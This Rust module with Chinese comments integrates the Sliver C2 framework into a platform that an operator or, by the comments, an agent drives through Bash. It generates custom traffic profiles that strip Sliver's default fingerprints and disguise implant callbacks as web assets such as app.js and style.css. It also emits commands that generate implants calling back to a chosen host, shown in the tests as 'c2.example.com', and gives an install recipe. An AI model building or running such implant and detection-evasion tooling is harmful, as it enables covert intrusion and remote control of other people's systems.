//! Sliver C2 集成桥：安装/使用配方、宿主工具状态探测与可配置流量画像（c2profile）生成。
//! 移植自 `Pojun-main/c2/sliver/sliver.go` 与 `agent/tools_sliver.go`。
//!
//! 边界：平台不自建交互式 Sliver C2——会话控制由操作者/Agent 通过 Bash 调用 `sliver-client`
//! 完成，平台只负责「配方 + 画像 + 状态」。流量画像结构与 Sliver `HTTPC2Config` 一致
//! （`implant_config` / `server_config`），所有可能暴露 Sliver 默认指纹的字段
//! （UA、路径、文件名、后缀、请求头、cookie、URL 参数）必须由调用方显式给出，不填原生默认值。

use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use std::collections::BTreeMap;

/// 对应 Sliver HTTP C2 的 name/value/probability 结构。
#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
pub struct NameValueProbability {
    pub name: String,
    pub value: String,
    pub probability: i32,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub method: Option<String>,
}

/// 对应 Sliver `HTTPC2ImplantConfig`（c2profile JSON 的 `implant_config`）。
#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
pub struct HTTPC2ImplantConfig {
    pub user_agent: String,
    pub chrome_base_version: i32,
    pub macos_version: String,
    pub nonce_query_args: String,
    pub url_parameters: Vec<NameValueProbability>,
    pub headers: Vec<NameValueProbability>,
    pub nonce_query_length: i32,
    pub nonce_mode: String,
    pub max_files: i32,
    pub min_files: i32,
    pub max_paths: i32,
    pub min_paths: i32,
    pub max_path_length: i32,
    pub min_path_length: i32,
    pub extensions: Vec<String>,
    pub files: Vec<String>,
    pub paths: Vec<String>,
}

/// 对应 Sliver `HTTPC2ServerConfig`（c2profile JSON 的 `server_config`）。
#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
pub struct HTTPC2ServerConfig {
    pub random_version_headers: bool,
    pub headers: Vec<NameValueProbability>,
    pub cookies: Vec<String>,
}

/// Sliver c2profile 完整 JSON 结构。
#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
pub struct C2ProfileConfig {
    pub implant_config: HTTPC2ImplantConfig,
    pub server_config: HTTPC2ServerConfig,
}

/// 生成 c2profile 的输入（全部显式提供，无原生默认指纹）。
#[derive(Clone, Debug, Default, Deserialize)]
#[serde(default)]
pub struct ProfileInput {
    pub name: String,
    pub user_agent: String,
    pub paths: Vec<String>,
    pub files: Vec<String>,
    pub extensions: Vec<String>,
    pub headers: BTreeMap<String, String>,
    pub cookies: Vec<String>,
    pub url_parameters: BTreeMap<String, String>,
    pub random_version_headers: bool,
    pub nonce_mode: String,
    pub nonce_query_length: i32,
    pub min_files: i32,
    pub max_files: i32,
    pub min_paths: i32,
    pub max_paths: i32,
    pub min_path_length: i32,
    pub max_path_length: i32,
    pub chrome_base_version: i32,
    pub macos_version: String,
}

fn clean_list(in_list: &[String]) -> Vec<String> {
    in_list
        .iter()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect()
}

fn clamp_int(v: i32, def: i32, lo: i32, hi: i32) -> i32 {
    let v = if v == 0 { def } else { v };
    v.clamp(lo, hi)
}

/// 把输入转成 Sliver c2profile 结构。UserAgent、Paths、Files、Extensions 至少各有一项。
pub fn build_profile(input: &ProfileInput) -> Result<C2ProfileConfig, String> {
    let name = input.name.trim();
    if name.is_empty() {
        return Err("sliver: 画像名 name 必填".into());
    }
    let ua = input.user_agent.trim();
    if ua.is_empty() {
        return Err("sliver: user_agent 必填（不要沿用 Sliver 默认 UA）".into());
    }
    let paths = clean_list(&input.paths);
    let files = clean_list(&input.files);
    let exts = clean_list(&input.extensions);
    if paths.is_empty() {
        return Err("sliver: paths 至少提供一条回调路径".into());
    }
    if files.is_empty() {
        return Err("sliver: files 至少提供一个文件名".into());
    }
    if exts.is_empty() {
        return Err("sliver: extensions 至少提供一个后缀（如 .js/.css/.png）".into());
    }
    if !(0..=999).contains(&input.chrome_base_version) {
        return Err("sliver: chrome_base_version 非法".into());
    }
    let mut mode = input.nonce_mode.trim().to_lowercase();
    if mode.is_empty() {
        mode = "query".into();
    }
    if mode != "query" && mode != "path" {
        return Err("sliver: nonce_mode 只支持 query / path".into());
    }

    let implant_headers: Vec<NameValueProbability> = input
        .headers
        .iter()
        .filter(|(k, _)| !k.trim().is_empty())
        .map(|(k, v)| NameValueProbability {
            name: k.clone(),
            value: v.clone(),
            probability: 100,
            method: None,
        })
        .collect();
    let url_params: Vec<NameValueProbability> = input
        .url_parameters
        .iter()
        .filter(|(k, _)| !k.trim().is_empty())
        .map(|(k, v)| NameValueProbability {
            name: k.clone(),
            value: v.clone(),
            probability: 100,
            method: None,
        })
        .collect();

    let mut cfg = C2ProfileConfig {
        implant_config: HTTPC2ImplantConfig {
            user_agent: ua.to_string(),
            chrome_base_version: input.chrome_base_version,
            macos_version: input.macos_version.trim().to_string(),
            nonce_query_args: "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
                .into(),
            url_parameters: url_params,
            headers: implant_headers,
            nonce_query_length: clamp_int(input.nonce_query_length, 12, 4, 64),
            nonce_mode: mode,
            max_files: clamp_int(input.max_files, 3, 1, 16),
            min_files: clamp_int(input.min_files, 1, 1, 16),
            max_paths: clamp_int(input.max_paths, 3, 1, 16),
            min_paths: clamp_int(input.min_paths, 1, 1, 16),
            max_path_length: clamp_int(input.max_path_length, 20, 4, 128),
            min_path_length: clamp_int(input.min_path_length, 4, 1, 128),
            extensions: exts,
            files,
            paths,
        },
        server_config: HTTPC2ServerConfig {
            random_version_headers: input.random_version_headers,
            headers: Vec::new(),
            cookies: clean_list(&input.cookies),
        },
    };
    if cfg.implant_config.min_files > cfg.implant_config.max_files {
        cfg.implant_config.min_files = cfg.implant_config.max_files;
    }
    if cfg.implant_config.min_paths > cfg.implant_config.max_paths {
        cfg.implant_config.min_paths = cfg.implant_config.max_paths;
    }
    if cfg.implant_config.min_path_length > cfg.implant_config.max_path_length {
        cfg.implant_config.min_path_length = cfg.implant_config.max_path_length;
    }
    Ok(cfg)
}

/// 生成可被 `c2profile import -f <file> -n <name>` 直接导入的 JSON（2 空格缩进）。
pub fn marshal_profile(cfg: &C2ProfileConfig) -> Result<String, String> {
    serde_json::to_string_pretty(cfg).map_err(|e| e.to_string())
}

pub fn profile_name(input: &ProfileInput) -> String {
    input.name.trim().to_string()
}

/// 返回导入画像并用于生成植入体的命令序列。
pub fn commands(name: &str, http_domain: &str, goos: &str, arch: &str) -> Vec<String> {
    let name = if name.trim().is_empty() {
        "<profile-name>"
    } else {
        name.trim()
    };
    let domain = if http_domain.trim().is_empty() {
        "<lhost>"
    } else {
        http_domain.trim()
    };
    let os = if goos.trim().is_empty() {
        "linux"
    } else {
        goos.trim()
    };
    let arch = if arch.trim().is_empty() {
        "amd64"
    } else {
        arch.trim()
    };
    vec![
        format!("c2profile import -f {name}.json -n {name}"),
        format!("c2profile --name {name}"),
        format!("generate --http {domain} --os {os} --arch {arch} --c2profile {name}"),
    ]
}

/// 安装与使用配方（只返回文本，不执行任何命令）。
pub fn recipe() -> String {
    [
        "Sliver C2 集成配方（平台不自建交互式 C2；会话控制走 Bash 调用 sliver-client）：",
        "1. 安装（宿主机 hosttools 已有 sliver-client / sliver-server 一键配方，也可手工下载 BishopFox/sliver release 资产）：",
        "   - Linux 资产是单文件 sliver-server_linux-amd64 / sliver-client_linux-amd64（按 GOARCH 选 arm64），chmod +x 后放 PATH。",
        "2. 启动服务端：sliver-server（multiplayer 模式会导出客户端连接配置 .cfg）。",
        "3. 客户端：sliver-client import <config.cfg> && sliver-client console。",
        "4. 导入自定义流量画像（不要用默认 HTTP profile，默认值有 Sliver 指纹）：",
        "     c2profile import -f <name>.json -n <name>",
        "     c2profile --name <name>        # 核对 UA / 路径 / 后缀 / 请求头 / cookie",
        "5. 用自定义画像生成植入体：",
        "     generate --http <lhost> --os <os> --arch <arch> --c2profile <name>",
        "6. 会话/监听器交互在 Bash 里用 sliver-client console 或 sliver-client 的单条命令完成；",
        "   平台只落配方与画像，不接住 Sliver 的回连流量（回连接收用 listener_start）。",
    ]
    .join("\n")
}

/// 宿主工具状态（名称/二进制名/是否可用/用途/安装类型），供 HTTP 状态接口与 `sliver_status` 工具共用。
pub fn sliver_tool_status(name: &str) -> Value {
    match crate::hostenv::find_tool(name) {
        Some(t) => {
            let bin = if t.bin.is_empty() { t.name } else { t.bin };
            let available = crate::hostenv::which_bin(bin).is_some()
                || crate::hostenv::which_bin(t.name).is_some();
            json!({
                "name": t.name,
                "bin": bin,
                "available": available,
                "purpose": t.purpose,
                "kind": t.kind,
            })
        }
        None => {
            let available = crate::hostenv::which_bin(name).is_some();
            json!({
                "name": name,
                "bin": name,
                "available": available,
                "purpose": "",
                "kind": "github",
            })
        }
    }
}

/// 状态响应体（HTTP `GET /business/sliver/status` 与 `sliver_status` 工具共用）。
pub fn status_payload() -> Value {
    json!({
        "client": sliver_tool_status("sliver-client"),
        "server": sliver_tool_status("sliver-server"),
        "recipe": recipe(),
    })
}

/// 把换行/逗号/分号分隔的文本切成去空白后的列表。
pub fn split_list(s: &str) -> Vec<String> {
    s.split(|c| matches!(c, '\n' | '\r' | ',' | ';'))
        .map(|x| x.trim().to_string())
        .filter(|x| !x.is_empty())
        .collect()
}

fn value_to_list(v: Option<&Value>) -> Vec<String> {
    match v {
        Some(Value::Array(arr)) => arr
            .iter()
            .filter_map(|x| x.as_str().map(|s| s.trim().to_string()))
            .filter(|s| !s.is_empty())
            .collect(),
        Some(Value::String(s)) => split_list(s),
        _ => Vec::new(),
    }
}

fn value_to_kv(v: Option<&Value>, sep: char) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    match v {
        Some(Value::Object(map)) => {
            for (k, val) in map {
                let key = k.trim().to_string();
                if !key.is_empty() {
                    out.insert(key, val.as_str().unwrap_or("").trim().to_string());
                }
            }
        }
        Some(Value::String(s)) => {
            for line in s.lines() {
                if let Some((k, val)) = line.split_once(sep) {
                    let key = k.trim();
                    if !key.is_empty() {
                        out.insert(key.to_string(), val.trim().to_string());
                    }
                }
            }
        }
        _ => {}
    }
    out
}

/// 兼容 JSON 数组/映射（HTTP API）与换行文本（Agent 工具）两种输入形式。
pub fn input_from_value(v: &Value) -> ProfileInput {
    let s = |k: &str| v.get(k).and_then(|x| x.as_str()).unwrap_or("").to_string();
    let b = |k: &str| v.get(k).and_then(|x| x.as_bool()).unwrap_or(false);
    let i = |k: &str| {
        v.get(k)
            .and_then(|x| x.as_i64())
            .unwrap_or(0)
            .clamp(i32::MIN as i64, i32::MAX as i64) as i32
    };
    ProfileInput {
        name: s("name"),
        user_agent: s("user_agent"),
        paths: value_to_list(v.get("paths")),
        files: value_to_list(v.get("files")),
        extensions: value_to_list(v.get("extensions")),
        headers: value_to_kv(v.get("headers"), ':'),
        cookies: value_to_list(v.get("cookies")),
        url_parameters: value_to_kv(v.get("url_parameters"), '='),
        random_version_headers: b("random_version_headers"),
        nonce_mode: s("nonce_mode"),
        nonce_query_length: i("nonce_query_length"),
        min_files: i("min_files"),
        max_files: i("max_files"),
        min_paths: i("min_paths"),
        max_paths: i("max_paths"),
        min_path_length: i("min_path_length"),
        max_path_length: i("max_path_length"),
        chrome_base_version: i("chrome_base_version"),
        macos_version: s("macos_version"),
    }
}

/// 生成 `sliver_profile` / HTTP 接口共用的结果体。
pub fn build_profile_response(v: &Value) -> Result<Value, String> {
    let pi = input_from_value(v);
    let cfg = build_profile(&pi)?;
    let raw = marshal_profile(&cfg)?;
    let name = profile_name(&pi);
    let domain = v.get("http_domain").and_then(|x| x.as_str()).unwrap_or("");
    let os = v.get("os").and_then(|x| x.as_str()).unwrap_or("");
    let arch = v.get("arch").and_then(|x| x.as_str()).unwrap_or("");
    let profile_val: Value = serde_json::from_str(&raw).unwrap_or(Value::Null);
    let mut m = Map::new();
    m.insert("name".into(), json!(name));
    m.insert("profile".into(), profile_val);
    m.insert("json".into(), json!(raw));
    m.insert("commands".into(), json!(commands(&name, domain, os, arch)));
    m.insert("recipe".into(), json!(recipe()));
    Ok(Value::Object(m))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn build_profile_validates_and_builds_sliver_json() {
        assert!(
            build_profile(&ProfileInput::default())
                .unwrap_err()
                .contains("name")
        );
        let no_ua = ProfileInput {
            name: "p1".into(),
            paths: vec!["/a".into()],
            files: vec!["a.js".into()],
            extensions: vec![".js".into()],
            ..Default::default()
        };
        assert!(build_profile(&no_ua).unwrap_err().contains("user_agent"));

        let input = ProfileInput {
            name: "wp-assets".into(),
            user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0.0.0".into(),
            paths: vec![" /static/js/app.js ".into(), "".into()],
            files: vec!["app.js".into(), "style.css".into()],
            extensions: vec![".js".into(), ".css".into()],
            headers: [("Referer".into(), "https://example.com/".into())]
                .into_iter()
                .collect(),
            cookies: vec!["sid=1".into()],
            url_parameters: [("v".into(), "1".into())].into_iter().collect(),
            random_version_headers: true,
            nonce_mode: "PATH".into(),
            min_files: 10,
            max_files: 2,
            chrome_base_version: 126,
            ..Default::default()
        };
        let cfg = build_profile(&input).unwrap();
        assert_eq!(cfg.implant_config.user_agent, input.user_agent);
        assert_eq!(cfg.implant_config.paths, vec!["/static/js/app.js"]);
        assert_eq!(cfg.implant_config.nonce_mode, "path");
        assert_eq!(cfg.implant_config.min_files, 2);
        assert_eq!(cfg.implant_config.max_files, 2);
        assert_eq!(cfg.implant_config.nonce_query_length, 12);
        assert!(cfg.server_config.random_version_headers);
        assert_eq!(cfg.server_config.cookies, vec!["sid=1"]);
        let raw = marshal_profile(&cfg).unwrap();
        let j: Value = serde_json::from_str(&raw).unwrap();
        assert_eq!(j["implant_config"]["user_agent"], json!(input.user_agent));
        assert_eq!(j["implant_config"]["headers"][0]["probability"], json!(100));
        assert_eq!(j["server_config"]["cookies"][0], json!("sid=1"));

        let cmds = commands("wp-assets", "c2.example.com", "windows", "amd64");
        assert_eq!(
            cmds,
            vec![
                "c2profile import -f wp-assets.json -n wp-assets",
                "c2profile --name wp-assets",
                "generate --http c2.example.com --os windows --arch amd64 --c2profile wp-assets",
            ]
        );
        assert!(recipe().contains("sliver-client import <config.cfg>"));
        assert!(recipe().contains("listener_start"));
    }

    #[test]
    fn input_parsing_accepts_lines_and_json() {
        let v = json!({
            "name": "p",
            "user_agent": "UA/1.0",
            "paths": "/a\n/b, /c",
            "files": "app.js; style.css",
            "extensions": ".js",
            "headers": "X-Custom: yes\nBadLine\nAccept: text/html",
            "cookies": ["c=1"],
            "url_parameters": "v=2",
            "nonce_mode": "query"
        });
        let pi = input_from_value(&v);
        assert_eq!(pi.paths, vec!["/a", "/b", "/c"]);
        assert_eq!(pi.files, vec!["app.js", "style.css"]);
        assert_eq!(pi.headers.len(), 2);
        assert_eq!(pi.headers["X-Custom"], "yes");
        assert_eq!(pi.url_parameters["v"], "2");
        assert_eq!(pi.cookies, vec!["c=1"]);
        assert!(build_profile_response(&v).is_ok());
    }
}
